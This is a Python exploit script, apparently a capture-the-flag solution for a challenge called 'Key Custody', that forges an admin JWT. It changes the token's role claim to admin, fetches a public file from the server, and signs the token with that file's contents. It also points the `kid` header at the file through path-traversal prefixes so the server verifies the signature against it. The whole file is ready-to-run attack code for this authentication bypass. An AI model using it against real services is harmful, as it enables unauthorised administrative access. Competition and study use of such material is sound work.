#!/usr/bin/env python3
"""Key Custody (CSCTF 2026): sign a token with a public file by pointing `kid` at it.

  python3 forge.py BASE_URL PUBLIC_FILE ADMIN_PATH TOKEN

TOKEN is the ordinary token the service issued to you. Standard library only.
"""
import base64
import hashlib
import hmac
import json
import sys
import urllib.error
import urllib.request

base, public_file, admin_path, token = sys.argv[1:5]


def encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def fetch(path, headers={}):
    request = urllib.request.Request(base + path, headers=headers)
    try:
        with urllib.request.urlopen(request, timeout=15) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as error:
        return error.code, error.read()


payload = token.split(".")[1]
claims = json.loads(base64.urlsafe_b64decode(payload + "=" * (-len(payload) % 4)))
claims["role"] = "admin"                        # keep `sub` as issued
status, key = fetch("/public/" + public_file)
assert status == 200, "public file not found"

for prefix in ("", "public/", "../public/", "../../public/"):
    header = {"alg": "HS256", "typ": "JWT", "kid": prefix + public_file}
    signed = encode(json.dumps(header).encode()) + "." + encode(json.dumps(claims).encode())
    signature = encode(hmac.new(key, signed.encode(), hashlib.sha256).digest())
    status, body = fetch(admin_path, {"Authorization": f"Bearer {signed}.{signature}"})
    print(status, header["kid"], body[:200].decode("utf-8", "replace") if status == 200 else "")
    if status == 200:
        break
